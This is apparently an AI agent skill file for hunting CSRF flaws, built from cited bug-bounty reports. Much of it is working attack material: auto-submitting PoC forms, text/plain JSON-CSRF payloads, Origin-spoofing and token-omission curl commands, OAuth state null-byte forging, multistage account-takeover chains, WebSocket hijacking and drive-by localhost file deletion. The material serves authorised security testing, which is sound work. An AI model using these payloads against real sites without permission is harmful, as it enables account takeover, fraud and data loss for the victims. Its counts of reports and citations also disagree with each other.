---
name: hunt-csrf
description: Hunting skill for csrf vulnerabilities. Built from 15 public bug bounty reports including modern variants — SameSite=Lax sibling-subdomain bypass (Argo CD CVE-2024-22424), GraphQL mutations-via-GET (GitLab $3,370), framework-wide CSRF middleware disabled (Stripe Dashboard $5,000), path-traversal CSRF-token bypass (GitHub Enterprise CVE-2022-23732 $10k), Origin-omission bypass (TikTok $2,500), OAuth-state null-byte (Streamlabs), WebSocket CSRF / CSWSH (Coda), default-SameSite email-change → ATO (YoYo Games $400), social-account-link CSRF (HackerOne), JSON-CSRF via text/plain on email-change (TikTok $500), plus a Duende BFF role-partitioned-antiforgery surface (2024-2026). Use when hunting modern CSRF — heavy emphasis on chain-to-ATO patterns.
sources: github, hackerone_public, bugcrowd_public, github_security_advisories
report_count: 25
---

## Shortcut: a raw HTTP client beats a real cross-origin page for header-check CSRF

A raw HTTP client (curl, Burp Repeater, any scripting client) is not a browser: it will send
whatever `Origin`/`Referer` header VALUE you set, from any path, on the same connection as your
authenticated cookie. Many apps that claim to defend against CSRF only do a naive **string check**
on the incoming `Origin`/`Referer` header (does it contain/equal some expected value?) rather than
real same-origin enforcement — you can satisfy that check directly by setting the header, with no
actual cross-site delivery (hosting an HTML page, a headless browser) required. This is faster and
more reliable than building a real attacker page for this exact pattern:
```
POST /profile HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Origin: https://a-domain-the-app-treats-as-trusted-or-attacker-controlled.example
Cookie: <authenticated session>

username=csrf_poc
```
If some text names a SPECIFIC origin/domain as the "expected" attacker page, that literal value is
often exactly what the server's check is looking for — try it verbatim in `Origin` (fall back to
`Referer` if `Origin` alone doesn't flip it). Only build a real cross-origin page (actual browser
delivery) when the target does genuine SameSite/fetch-based origin enforcement that a spoofed header
can't satisfy.

## Autonomous Testing Priority

**CSRF only matters on state-changing actions that a browser could be tricked into making cross-site.**

**Testing flow:**
1. **GET the form endpoint** to establish a baseline and check what fields exist (look for hidden `csrf_token`, `authenticity_token`, `_token`, `csrfmiddlewaretoken` fields).
2. **POST the state-changing action without any CSRF token field.** Send only the functional parameters (email, amount, etc.).
3. **Use a "simple-request" Content-Type** — `application/x-www-form-urlencoded`, `multipart/form-data`, OR `text/plain` are the three CORS "simple" content-types a cross-origin form can send with no preflight. A JSON endpoint is CSRF-resistant **only if the server rejects those** — if it also accepts a `text/plain` body (common), craft a `text/plain` payload that parses as valid JSON (see the JSON-CSRF-via-text/plain section). Don't skip a JSON endpoint on the assumption that `application/json` alone is protective.
4. **If the action succeeds (2xx, no "invalid token" error) → CSRF is confirmed.**

**High-value targets (in order of impact):**
- Email/password change → account takeover
- Money transfer or payment → financial fraud
- Admin actions (role assignment, user deletion)
- OAuth social-account linking → persistent ATO

**Token bypass techniques when a token IS present:**
- Omit the token field entirely — some frameworks only validate if the field exists, not if it's absent
- Send an empty value (`_token=`) — some validate format, not presence
- Copy a token from another session — some tokens aren't tied to the session

**Scope:** Don't test CSRF on login forms (no existing session to exploit), logout (no real impact), or read-only GET endpoints.

---

## Crown Jewel Targets

CSRF becomes high-value when it touches **state-changing actions with account-level or financial consequences**. The highest-paying targets are:

- **Account takeover vectors**: OAuth/SSO flows (RelayState manipulation), social account linking/unlinking (Oculus-Facebook, SocialClub), import-friends features that expose OAuth tokens
- **Authentication infrastructure**: Login CSRF, session fixation via CSRF, forced account association
- **API endpoints accepting cross-origin POST**: JSON APIs, heartbeat/activity APIs, anything that skips Content-Type enforcement
- **Third-party integrations**: Grafana, monitoring dashboards, embedded analytics — often lag on CSRF protections
- **Social platforms**: Twitter/X collections, friend imports, social graph mutations — high-volume, authenticated actions with real user impact

**Asset types that pay most:** Core product auth flows > API gateways > third-party integrations running on subdomains > admin panels.

---

## Attack Surface Signals

### URL Patterns
```
/oauth/authorize?RelayState=
/accounts/link
/import/friends
/api/v*/heartbeat
/api/v*/collect
/monitoring/* (Grafana, Prow, Prometheus)
/auth/saml/callback
/connect/* (social integrations)
```

### Response Header Signals
```
# Missing or weak SameSite cookie attributes
Set-Cookie: session=abc123; HttpOnly        # no SameSite = vulnerable
Set-Cookie: session=abc123; SameSite=None   # explicitly allows cross-site

# Missing CSRF headers
# No X-Frame-Options or permissive CORS
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true      # dangerous combo
```

### JS / DOM Patterns
```javascript
// Static or predictable CSRF tokens
meta[name="csrf-token"]   // grep if value changes across sessions
authenticity_token        // Rails — check if reused across page loads

// JSON endpoints without Content-Type enforcement
fetch('/api/heartbeat', {method: 'POST', body: JSON.stringify(data)})

// No CSRF token in form at all
<form method="POST" action="/accounts/link">  // no hidden token field
```

### Tech Stack Signals
- **Rails apps**: Look for `authenticity_token` — test if it's static per session
- **Django apps**: Check `csrfmiddlewaretoken` — test cross-user/session reuse
- **Grafana instances**: CVE-2022-21703 — check version via `/api/health`
- **SAMLv2/OIDC flows**: `RelayState` parameter rarely validated
- **Express/Node APIs**: Often skip CSRF middleware on `/api/*` routes

---

## Step-by-Step Hunting Methodology

1. **Map all state-changing endpoints** — Spider authenticated session, filter for POST/PUT/DELETE/PATCH. Note every form and AJAX call.

2. **Check cookie SameSite attributes** — In DevTools → Application → Cookies. Flag any session cookie without `SameSite=Strict` or `Lax`.

3. **Test token staticness** — Log in twice (different sessions or incognito). Compare `authenticity_token` / `csrfmiddlewaretoken` / `csrf-token` values across:
   - Same session, different page loads (should be different)
   - Different sessions for same user
   - Different users entirely

4. **Test token omission** — Remove the CSRF token field entirely from a POST request. If the server returns 200, you have CSRF.

5. **Test token substitution** — Replace the token with one from a different session. Server accepting it = broken validation.

6. **Test JSON endpoints for form-POST CSRF** — Check if Content-Type is enforced:
   - Send `application/x-www-form-urlencoded` to a JSON endpoint
   - Send `text/plain` with a JSON body
   - If accepted, HTML form can trigger it cross-origin

7. **Hunt OAuth/SSO RelayState** — Intercept SAML/OIDC flows. Test if `RelayState` is validated for same-origin. Inject external URLs.

8. **Check social linking flows** — Every "connect your X account" feature. These often use redirect-based OAuth where CSRF on the callback can associate an attacker's social account.

9. **Test third-party dashboards on subdomains** — Grafana, Kibana, Prometheus. Check version, apply known CVEs, test default CSRF posture.

10. **Build PoC HTML page** — Host on a different origin, fire the request, confirm cookies are sent and action executes.

---

## Payload & Detection Patterns

### Basic CSRF PoC (Form POST)
```html
<html>
<body onload="document.forms[0].submit()">
  <form method="POST" action="https://target.com/api/v1/account/link">
    <input type="hidden" name="provider" value="attacker_account_id" />
    <input type="hidden" name="token" value="oauth_token_here" />
  </form>
</body>
</html>
```

### JSON CSRF via text/plain (bypasses Content-Type check)
```html
<html>
<body onload="document.forms[0].submit()">
  <form method="POST" action="https://target.com/api/heartbeat"
        enctype="text/plain">
    <!-- browser sends: {"status":"ok","x":"=padding"} -->
    <input type="hidden" name='{"status":"ok","x":"' value='padding"}' />
  </form>
</body>
</html>
```

### curl: Test CSRF token omission
```bash
# Capture a valid request, then replay without token
curl -s -X POST https://target.com/settings/email \
  -H "Cookie: session=YOUR_SESSION" \
  -d "email=attacker@evil.com" \
  -v 2>&1 | grep -E "HTTP|location|error"
```

### curl: Test token reuse across sessions
```bash
# Get token from session A
TOKEN_A=$(curl -s https://target.com/settings -H "Cookie: session=SESSION_A" \
  | grep -oP 'authenticity_token[^"]*value="\K[^"]+')

# Use token A in session B's request
curl -s -X POST https://target.com/settings/update \
  -H "Cookie: session=SESSION_B" \
  -d "authenticity_token=$TOKEN_A&email=test@test.com" \
  -v
```

### Grep patterns for recon
```bash
# Find CSRF token fields in HTML responses
grep -Eo 'name="(csrf|_token|authenticity_token|csrfmiddlewaretoken)"[^>]*value="[^"]+"'

# Find forms without CSRF tokens
grep -B5 -A20 '<form method="[Pp][Oo][Ss][Tt]"' response.html | grep -L "csrf\|token\|nonce"

# Check SameSite in response headers
curl -sI https://target.com/login | grep -i "set-cookie"

# Find RelayState parameters
grep -r "RelayState" --include="*.js" .
```

### Grafana CVE-2022-21703 version check
```bash
curl -s https://monitoring.target.com/api/health | jq '.version'
# Vulnerable: < 8.3.5, < 8.4.3, < 7.5.15
```

---

## Common Root Causes

1. **Static CSRF tokens per session** — Developers generate one token at login and reuse it. Airbnb bug: `authenticity_token` was the same across all page loads for a session, making it trivially leakable.

2. **Token not tied to user identity** — Token is valid server-wide or rotates on a schedule, not per-user/session. Mozilla bug: `csrftoken` reusable across users.

3. **Missing token on "secondary" endpoints** — Developers protect login/signup but forget API endpoints, import flows, or webhook handlers.

4. **JSON API assumption of safety** — Belief that `Content-Type: application/json` prevents CSRF. It does via CORS preflight — unless the server also accepts `text/plain` or `application/x-www-form-urlencoded`.

5. **SameSite=None for cross-site embeds** — Developers set `SameSite=None` to support iframe embeds or third-party integrations, inadvertently re-enabling CSRF.

6. **OAuth RelayState not validated** — Developers implement SAML/OIDC but treat `RelayState` as a redirect hint, not a CSRF state parameter requiring cryptographic binding.

7. **Framework misconfiguration** — CSRF middleware excluded for `/api/*` routes in Django/Rails because "API clients don't need it," but browser-based JS clients do.

8. **Third-party software defaults** — Grafana, Kibana, Jenkins shipped with weak or no CSRF protection in older versions; teams don't patch or check.

---

## Bypass Techniques

### Defense: SameSite=Lax cookies
**Bypass:** Top-level navigation GET requests still work. If the sensitive action can be triggered via GET (or if a redirect chain converts POST→GET), Lax doesn't protect it. Also: subdomains can still set cookies for parent domain.

### Defense: CSRF token present
**Bypasses:**
- Token is static per session — steal via XSS, Referer leakage, or cached page
- Token not validated server-side — just remove it and try
- Token validated by length/format only — submit a fake but correctly-formatted value
- Token tied to session but session is predictable

### Defense: `Content-Type: application/json` enforcement
**Bypass:** Use `text/plain` enctype with crafted form input names that produce valid JSON. Server receives JSON body, skips CORS preflight.

### Defense: Referer/Origin header check
**Bypasses:**
- Null Origin: use sandboxed iframe (`<iframe sandbox="allow-scripts allow-forms">`)
- Subdomain bypass: if `*.target.com` is trusted and you have XSS on any subdomain
- Referer stripping: HTTPS→HTTP transitions strip Referer header
- Weak matching: `target.com.evil.com` passes naive string matching

### Defense: Double-submit cookie pattern
**Bypass:** If attacker can set cookies (subdomain takeover, cookie injection via HTTP), they can set both the cookie and the form field to matching attacker-controlled values.

### Defense: Custom request header (e.g., `X-Requested-With`)
**Bypass:** Simple requests (form POST, `text/plain`) don't trigger preflight and can't set custom headers — but some servers only check for header *presence*, not value, and some frameworks accept requests without it.

---

### Mobile-app CSRF via custom-scheme deeplink
CSRF is not browser-only. For targets with a mobile app, enumerate exported deeplink / custom-scheme handlers (`scheme://action` from the Android manifest / iOS `Info.plist`) and test whether opening one performs a state-changing action (follow, link, purchase) using the app's ambient session with no CSRF token — deliverable to a victim by a plain link or a QR code. Disclosed: reports/583987, reports/805073.

## Gate 0 Validation

1. **What can the attacker DO right now?** — The attacker must be able to trigger a specific state-changing action (account linking, email change, data deletion, social association) on behalf of the victim without any interaction beyond visiting a URL or page.

2. **What does the victim LOSE?** — Identify the concrete harm: account access (ATO), data exposure, financial loss, reputation damage. "A CSRF token is missing" is not impact — "attacker can link their Oculus account to victim's Facebook account, gaining full profile access" is impact.

3. **Can it be reproduced in 10 minutes from scratch?** — You must be able to: (a) create attacker and victim accounts, (b) host a static HTML PoC, (c) have victim visit PoC, (d) confirm the action executed in victim's account — all within 10 minutes with no additional prerequisites.

---

## Real Impact Examples

### Scenario 1: Social Account Takeover via Import Friends (Rockstar Games)
An attacker crafted a malicious page targeting the "Import Friends" OAuth integration. When an authenticated SocialClub user visited the page, the CSRF triggered the OAuth token exchange with an attacker-controlled social account. The victim's SocialClub account became permanently linked to the attacker's Facebook/social identity, enabling full account access without the victim's knowledge. Rated high severity due to complete account compromise path.

### Scenario 2: Facebook Account Hijacking via Oculus Integration CSRF
During Oculus-Facebook account linking, the OAuth callback lacked proper CSRF state validation. An attacker could craft a URL that, when loaded by an authenticated Facebook user who had started the Oculus linking flow, would associate the attacker's Oculus device credentials with the victim's Facebook account. The attacker then had persistent access to the victim's Facebook profile through the Oculus app. The attack required only that the victim click a link while logged into Facebook.

### Scenario 3: JSON API CSRF on Heartbeat/Activity Tracking
A POST endpoint accepting `application/json` was assumed CSRF-safe by developers. A researcher crafted an HTML form using `enctype="text/plain"` with an input name designed to produce syntactically valid JSON when submitted. The browser sent the request cross-origin without a preflight (no custom headers, `text/plain` is a simple request), cookies were attached, and the server processed the JSON body as legitimate — silently logging attacker-controlled activity data under the victim's account identity.

---

## Disclosed Report Citations (2020-2024)

Real, verified bug-bounty / coordinated-disclosure cases. Four chain CSRF to full ATO; all five are modern (SameSite-era).

1. **Argo CD — SameSite=Lax bypass via sibling subdomain + Content-Type abuse (CVE-2024-22424)** ([GHSA-92mw-q256-5vwg](https://github.com/argoproj/argo-cd/security/advisories/GHSA-92mw-q256-5vwg) · [Writeup](https://blog.calif.io/p/argo-cd-csrf))
    - Subclass: SameSite=None/Lax misconfig chain — same parent-domain bypass + JSON CSRF via missing Content-Type enforcement
    - Payload: hosted on `marketing.victim.com`, target `argocd.internal.victim.com` → `fetch('https://argocd.internal.victim.com/api/v1/applications', {method:'POST', credentials:'include', body:'{"metadata":{"name":"pwn"},"spec":{"source":{"repoURL":"https://attacker/manifest.git"}}}'})`
    - Root cause: Argo CD did not enforce `Content-Type: application/json`, and SameSite=Lax is moot when the attacker controls any sibling subdomain of the shared parent
    - Year: 2023 reported, fixed Jan 2024 in 2.7.16/2.8.8/2.9.4

2. **GitLab — CSRF on `/api/graphql` via GET-converted mutations** ([H1 #1122408](https://hackerone.com/reports/1122408))
    - Subclass: GET-state-changing endpoint (GraphQL mutations through GET requests)
    - Payload: `<img src="https://gitlab.com/api/graphql?query=mutation{createSnippet(input:{title:%22x%22,visibilityLevel:public,content:%22pwn%22}){snippet{id}}}">`
    - Root cause: backend skipped `X-CSRF-Token` validation when the HTTP method was GET; GraphQL accepted mutations via `?query=mutation{...}` query string
    - Year: 2021 — **$3,370**

3. **Stripe Dashboard — CSRF middleware disabled by code change** ([H1 #1483327](https://hackerone.com/reports/1483327))
    - Subclass: framework misconfiguration — middleware globally disabled
    - Payload: `<form method="POST" action="https://dashboard.stripe.com/account/settings" enctype="text/plain"><input name='{"business_name":"pwned","x":"' value='"}'></form>` + auto-submit script
    - Root cause: 2022-02-14 deploy inadvertently turned off CSRF middleware across all Stripe Dashboard endpoints
    - Year: 2022 — **$5,000** ($2,500 × 2 researchers)

4. **GitHub Enterprise Server — CSRF bypass via path traversal (CVE-2022-23732)** ([H1 #1497169](https://hackerone.com/reports/1497169))
    - Subclass: CSRF token validation bypass (path traversal smuggles request past token check)
    - Payload: `<form method=POST action="https://ghes.victim.com/setup/api/start/..%2f..%2fadmin%2fusers"><input name=login value=attacker></form>`
    - Root cause: router matched the post-traversal path for execution but pre-traversal path for CSRF-protection scope, so the protected endpoint was reached without a valid token
    - Year: 2022 — **$10,000**

5. **HackerOne self — CSRF on social account linking → ATO** ([H1 #1727221](https://hackerone.com/reports/1727221))
    - Subclass: account-link CSRF (social provider attach without state binding)
    - Payload: `<img src="https://hackerone.com/users/social_accounts/google?code=ATTACKER_CODE&state=PREDICTABLE">` — victim's browser completes attacker-initiated link flow
    - Root cause: token bound to OAuth-link callback was either reused across attempts or not user-bound, so attacker-issued link callbacks were accepted on the victim's session — attacker's Google account becomes a valid login path = ATO
    - Year: 2022 — informational scope on H1 self-program, but public PoC

---

## Duende BFF — Role-Partitioned Antiforgery (2024-2026 surface)

Duende BFF (commercial successor to IdentityServer4) is the canonical ASP.NET Core BFF library for SPAs. Its antiforgery primitive is **non-standard and not user-bound**: instead of ASP.NET Core's per-session/per-user double-submit token, Duende only requires the presence of a **static header `X-CSRF: 1`** on every BFF-mapped endpoint. The header value is identical for every caller; it exists only to force a CORS preflight on cross-origin calls. This collapses CSRF defence to "same-origin + session cookie present" — and produces several distinct attack patterns when one BFF serves multiple privilege partitions.

**Architecture primer:** browser↔BFF authenticates via an encrypted HttpOnly session cookie (default `.AspNetCore.Cookies`); BFF↔API uses OAuth tokens cached server-side. Endpoints registered via `MapBffManagementEndpoints` / `MapRemoteBffApiEndpoint` / `MapBffApiEndpoint` enforce `X-CSRF: 1` and session presence — nothing else. ([docs.duendesoftware.com/bff](https://docs.duendesoftware.com/bff/), [Duende blog Mar 2025](https://duendesoftware.com/blog/20250325-understanding-antiforgery-in-aspnetcore))

### Attack class 1 — `X-CSRF: 1` is not user-bound, so cross-role replay succeeds same-origin

When a single BFF serves `/admin/*` and `/user/*` partitions, the antiforgery primitive cannot distinguish role-A from role-B. Any same-origin script that can land an XHR with `X-CSRF: 1` and the victim's session cookie reaches admin endpoints if the victim has the admin role. Stock ASP.NET Core antiforgery (which binds the token to `HttpContext.User.Identity.Name` and rejects on identity change) does the right thing here; Duende BFF does not. ([docs.duendesoftware.com/bff/fundamentals/options](https://docs.duendesoftware.com/bff/fundamentals/options/))

**Payload shape:** from a logged-in low-priv session, `fetch('/bff/admin/users/delete?id=42', {credentials:'include', headers:{'X-CSRF':'1'}})` — succeeds if the victim's session happens to hold the admin role and the attacker can land any same-origin script (self-XSS, subdomain-takeover JS, dependency-confusion).

### Attack class 2 — SignalR/WebSocket carve-out (the `/negotiate` shortcut)

Browser WebSockets cannot send custom headers, so `X-CSRF: 1` cannot be enforced on the upgrade. Developers routinely work around this by **excluding SignalR hub paths from BFF antiforgery** (`MapHub<X>().DisableAntiforgery()` or registering them as non-BFF endpoints). Once excluded, any same-site origin (including a takenover sibling subdomain or a stored-XSS page) can open the WS with the ambient session cookie → CSRF-over-WebSocket to invoke hub methods that mutate state.

**Payload shape:** cross-origin page opens `new WebSocket("wss://bff.example.com/hubs/admin")` — browser sends session cookie, no `X-CSRF` required, attacker invokes `DeleteUser(id)` via standard SignalR JSON frame. ([DuendeArchive/Support#972](https://github.com/DuendeArchive/Support/issues/972), [learn.microsoft.com/aspnet/core/signalr/security](https://learn.microsoft.com/en-us/aspnet/core/signalr/security))

### Attack class 3 — Cookie-domain wildcarding turns subdomain takeover into session fixation

BFF session cookies default to host-only, but developers commonly override with `options.Cookie.Domain = ".example.com"` to share login across `app.example.com` and `admin.example.com`. This drops the `__Host-` prefix protection. Take over `legacy.example.com` (CNAME to deprovisioned Heroku/S3) → set `Set-Cookie: .AspNetCore.Cookies=<attacker_session>; Domain=.example.com` → victim hits `app.example.com` carrying attacker's session = session-fixation ATO. ([nestenius.se BFF cookie hardening](https://nestenius.se/net/bff-in-asp-net-core-3-the-bff-pattern-explained/))

### Evidence strength

No Duende.BFF-direct CVE exists as of 2026-05. The three classes above are **design-level / documented behaviour** that becomes a live finding when paired with a co-resident primitive (same-origin script execution, SignalR carve-out, or subdomain takeover). Report severity should lean on the chain's business impact rather than CVE citation. Adjacent confirmed CVEs in the Duende ecosystem: CVE-2025-26620 (`Duende.AccessTokenManagement` race), CVE-2024-51987 (`Duende.AccessTokenManagement.OpenIdConnect` incorrect-token-after-refresh), CVE-2024-39694 (`Duende.IdentityServer` open redirect). ([Duende advisories on GitHub](https://github.com/advisories?query=duende))

### Hunting checklist

1. `curl https://target/bff/user -H 'X-CSRF: 1' -b '<session>'` — dumps the full claim set including internal IDs, role names, tenant IDs (info disclosure on its own).
2. Inspect `Set-Cookie` on `/bff/login` callback — flag `Domain=` attribute (vs `__Host-` prefix); flag missing `Secure`/`HttpOnly`.
3. From a low-priv session, replay admin-partition POSTs with `X-CSRF: 1` to confirm no per-role token binding.
4. Enumerate SignalR/WS hubs (`/hubs/*`, `/signalr/*`) — open without `X-CSRF`; if 101 Switching Protocols, CSWSH-style attacks viable.
5. Subdomain inventory + DNS-takeover scan for any `*.example.com` if BFF cookie has `Domain=.example.com`.

---

## Related Skills & Chains

- **`hunt-xss`** — Any XSS on a trusted origin neutralizes CSRF defenses (token, SameSite, Origin check) instantly. Chain primitive: XSS reads the `meta[name=csrf-token]` value and same-origin-fetches `/accounts/email` with attacker payload → one-click ATO via attacker-page postMessage triggering the stored XSS to perform the state change.
- **`hunt-auth-bypass`** — CSRF combined with an auth-bypass primitive lets attacker-side scripts perform state changes that should have required step-up auth. Chain primitive: CSRF on `/settings/password` reaches an endpoint that skips the re-auth check → password change executes without the victim ever entering their current password → ATO.
- **`hunt-oauth`** — OAuth/SAML `state`/`RelayState` is structurally a CSRF token; missing validation here is account-linking CSRF. Chain primitive: attacker initiates OAuth on their account, sends victim the `/callback?code=X&state=` URL → victim's logged-in browser completes the link → attacker's social identity now controls victim's account.
- **`security-arsenal`** — Reach for the CSRF PoC templates (form POST, `enctype=text/plain` JSON, sandboxed-iframe null-origin, base64 multipart bypass) before writing one from scratch; also the WAF-bypass header variants for Origin/Referer checks.
- **`triage-validation`** — Run the Pre-Severity Gate before submitting CSRF on a logout endpoint or any action without state-change consequence — those are the canonical N/A traps. Confirm victim LOSES something concrete (account access, money, data), not just "a request executed."

---

## PortSwigger gap-fill (2026-09-05)
Token-validation flaw ladder: token **not tied to the session** (use your own valid token against the
victim); token tied to a **non-session cookie** (set it via a separate injection/header); token
**simply duplicated in a cookie** (double-submit — set both to the same attacker value). SameSite
bypasses: **Lax + GET method override** (state-changing GET), **on-site gadget** (a same-site
redirect/open-redirect turns your request into a same-site one), **vulnerable sibling domain**
(XSS on `a.site.com` issues the request cross-site-but-same-site). Referer: bypass when validation
only fires **if the header is present** (strip it via `Referrer-Policy: no-referrer` meta) or is a
substring/prefix check (`?target.com` in your URL).

---

## Techniques From Disclosed Paid Reports (HackerOne)

Concrete, self-contained methods distilled from disclosed paid reports. Each is distinct from the
patterns above — no duplicates. Use alongside the token/SameSite ladders already covered.

### T1 — Multi-tenant SaaS: `SameSite=Lax` is worthless when victim tenants share your cookie suffix
The Argo CD case (#1) is the self-hosted sibling-subdomain variant. The SaaS variant is more common
and often overlooked: a managed-hosting provider puts every customer on `<tenant>.<provider>.com`,
and the dashboard sets its auth cookie `SameSite=Lax; Secure` on the **shared parent suffix** so it
rides along to every sibling tenant. Spin up your **own paid/trial tenant** (`attacker.provider.com`),
host the CSRF page there — it is now same-site to every victim tenant, so Lax permits top-level-nav
GET and the request carries the victim's `grafana_session`/auth cookie.
- Detection: `curl -sI https://<tenant>.<provider>.com/login | grep -i set-cookie` → flag
  `SameSite=Lax` (or none) with no per-tenant cookie-domain isolation. Confirm the cookie name is
  identical across two tenants you control.
- PoC: from `attacker.aivencloud.com`, `<form action="https://victim.aivencloud.com/api/...">` auto-submit,
  or a GET `<img>`/top-level redirect for GET-state-change endpoints.
- Grafana 0-day on Aiven: [H1 #1458236](https://hackerone.com/reports/1458236) ·
  CVE-2022-21703 cross-origin RF on prow-canary: [H1 #1466765](https://hackerone.com/reports/1466765) [$100]
  (`curl -s https://mon.target/api/health | jq .version` → vuln <8.3.5/<8.4.3/<7.5.15).

### T2 — Content-Type switch flips a "JSON-only, protected" endpoint into a zero-click form CSRF
When an account/profile endpoint normally takes `application/json` but the server also parses
`application/x-www-form-urlencoded`, you don't need the text/plain-JSON trick at all — just resend
the body as urlencoded from a plain auto-submitting `<form>`. Confirmed path to full ATO by changing
username+email+password with zero clicks.
- Steps: (1) capture the real JSON request; (2) in Repeater switch `Content-Type` to
  `application/x-www-form-urlencoded` and body to `username=x&email=attacker@evil.com&password=Pwn1`;
  (3) if it still returns 2xx and the change lands → build the HTML form (no token field) and deliver.
- [H1 #1624421](https://hackerone.com/reports/1624421) [$500] — `/user/account` email change → ATO.

### T3 — OAuth `state` CSRF bypass: null-byte / malformed-state defeats the equality check
Account-link flows compare the returned `state` to the stored one. If the comparison truncates or
normalizes, you can forge an attacker-chosen `state` that still passes: append a **null byte** (`%00`)
or other garbage so the stored-vs-returned check short-circuits, letting the attacker's OAuth `code`
complete the link on the **victim's** session → attacker's social identity becomes a login path = ATO.
- PoC: host `<img src="https://victim.com/connect/twitch/callback?code=ATTACKER_CODE&state=STORED%00anything">`
  (or auto-submit form) → victim's logged-in browser finishes linking attacker's provider account.
- [H1 #1046630](https://hackerone.com/reports/1046630) — Streamlabs one-click ATO via `%00` in `state`.
- Related import-friends/link ATO: [H1 #901728](https://hackerone.com/reports/901728) (SocialClub).

### T4 — OIDC/SSO `state` leaked in the mismatch/error response makes the anti-CSRF state useless
A subtle anti-pattern: on a state mismatch the server returns the **expected** `state` value in the
JSON error body (for "debugging"). The attacker reads that value, replays with it, and the CSRF
protection is defeated — the state is no longer a secret.
- Detection: send a login/callback with a deliberately wrong `state`; grep the response body/JSON for
  the correct `state`/nonce echoed back. Any reflection of the server-side secret = broken.
- [H1 #1878381](https://hackerone.com/reports/1878381) [$500] — Nextcloud OIDC login CSRF.

### T5 — Multistage CSRF: chain two forged requests to reach step-up-gated ATO
Some sensitive changes need two steps (e.g. set security answer, then use it to reset the password).
If **neither** step validates a CSRF token server-side, deliver both requests in sequence from one
page (second form fires after the first resolves) to walk the whole state machine and take the account.
- PoC: page auto-submits form A (`changeSecurityAnswer`), `onload`/iframe-chains form B
  (`changePassword` / `resetWithAnswer`) → attacker sets both the answer and the new password.
- [H1 #1208453](https://hackerone.com/reports/1208453) — autochoice.fas.gsa.gov change-security-Q + change-password ATO.
- Security-question → reset chain also: [H1 #2652603](https://hackerone.com/reports/2652603).

### T6 — CSRF that adds an attacker-controlled 2FA number = MFA bypass → ATO
CSRF on the "add phone for 2FA" endpoint lets the attacker register **their own** number as a second
factor on the victim's account. Where the flow also auto-verifies (code sent to attacker), the attacker
now satisfies 2FA and logs in — CSRF escalated to full MFA bypass/ATO. High-value: treat every
"add 2FA device / recovery contact / passkey" endpoint as a crown-jewel CSRF target.
- [H1 #155774](https://hackerone.com/reports/155774) [$500] — Slack, add optional 2FA mobile number via CSRF.
- Integration-link CSRF (connect external account to victim): [H1 #170552](https://hackerone.com/reports/170552) [$2500].

### T7 — Client-Side Path Traversal (CSPT) → CSRF on a same-origin fetch
When client JS builds an API path from a URL-controlled value (e.g. `/api/v1/${id}/action`) and `id`
can contain `../`, an attacker-supplied value traverses to a **different same-origin state-changing
endpoint**. The request is same-origin (CSRF tokens/headers auto-attached by the app's own fetch
wrapper), so it bypasses token defenses entirely — effectively CSRF driven through the victim's own page.
- Detection: look for `fetch('/api/.../' + param)` / template literals where `param` comes from
  `location`/query/path; inject `..%2f..%2f<target-endpoint>` and watch the Network tab resolve to a
  mutating route.
- [H1 #2473862](https://hackerone.com/reports/2473862) — LINE Developers Console CSPT → effective CSRF.

### T8 — Cross-Site WebSocket Hijacking via Origin-check bypass with special characters
WS upgrades can't carry custom headers, and an Origin **allow-list regex** that is too loose is
bypassable: backtick `` ` ``, `$`, and other delimiters have been used to make a malicious origin
match. Once Origin passes, a cross-site page opens the socket with the victim's ambient cookie and
sends/receives authenticated frames (CSWSH).
- Detection: enumerate `/socket.io/`, `/hubs/*`, `wss://` upgrades; from an attacker origin open
  `new WebSocket("wss://target/...")`; if `101 Switching Protocols` and frames flow → vulnerable.
- [H1 #931197](https://hackerone.com/reports/931197) — socket.io 2.3.0 origin bypass via `` ` `` / `$`.

### T9 — SAML `RelayState` open redirect → third-party access-token theft
`RelayState` is a post-login redirect target saved in the SSO flow. If it isn't validated to an
on-site URL, an attacker seeds it with `https://attacker.com`; after the victim authenticates via a
federated IdP the app 302s to the attacker, leaking the OAuth `code`/access token (Bitbucket, Google,
Salesforce, Twitter tokens) in the URL/Referer → repo/account access + phishing. Structurally this is
the CSRF-state-as-redirect failure.
- Detection: intercept `/users/auth/saml` / `/auth/saml/callback`; tamper `RelayState=//attacker.com`
  and check the final redirect/token exposure.
- [H1 #1923672](https://hackerone.com/reports/1923672) [$2450] — GitLab SAML RelayState → access-token theft.

### T10 — Drive-by arbitrary file deletion via unprotected local dev-tool routes
Local developer tooling (mail previewers, debug consoles) bound to `localhost`/`127.0.0.1` frequently
ships with no CSRF protection. A public web page the developer visits can POST to `http://localhost:<port>/...`
to delete/modify files — path-traversal in the route name reaches files outside the intended dir. Firefox/Safari
(which don't block the cross-site localhost request the way Chrome's PNA does) are the delivery browsers.
- [H1 #1353103](https://hackerone.com/reports/1353103) [$750] — GitLab GDK `letter_opener_web` drive-by file deletion.
- Desktop-client deep-link forcing arbitrary POST: [H1 #1741430](https://hackerone.com/reports/1741430) (Nextcloud client).

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques. Fetch the URL when a technique looks directly applicable to a target.

### CSPT2CSRF: Client-Side Path Traversal to Cross-Site Request Forgery (2024)
- **What:** Abuse client-side path traversal in API calls to turn same-origin requests into CSRF — bypasses SameSite cookies and CSRF tokens entirely
- **When to use:** target SPA constructs API URLs from user-controlled path segments (e.g. `/api/users/{id}/profile` where `id` comes from URL hash/query)
- **Key insight:** inject `../` into the path segment to redirect the SPA's own authenticated fetch() to a state-changing endpoint — the request carries the session cookie and any CSRF header because it's same-origin from the browser's perspective
- URL: https://blog.doyensec.com/2024/07/02/cspt2csrf.html

### Cloudflare Image Proxy as a CSPT Gadget (2025)
- **What:** Cloudflare's image resizing proxy can be abused as a cross-origin CSPT gadget
- **When to use:** target uses Cloudflare image resizing (`/cdn-cgi/image/`) and has CSPT in any path
- **Key insight:** the proxy follows redirects and can be chained with CSPT to make the CSRF cross-origin — turning a same-site path traversal into a cross-site attack vector
- URL: https://blog.voorivex.team/cloudflare-image-proxy-as-a-cspt-gadget-a-cross-origin-cspt-exploit

### Bypassing WAFs to Exploit CSPT Using Encoding Levels (2024)
- **What:** WAFs that decode path traversal once miss double/triple-encoded `../` in CSPT attacks
- **When to use:** target has WAF blocking `../` but the client-side JS decodes the path before using it
- **Key insight:** encode at the right level so the WAF sees `%252F..%252F` (harmless) but the client JS decodes it to `/../` before constructing the fetch URL
- URL: https://matanber.com/blog/cspt-levels

### Client-Side Path Traversal attacks (2022, #9 top-10)
- **What:** The foundational research introducing CSPT as a bug class — how SPAs construct API URLs unsafely
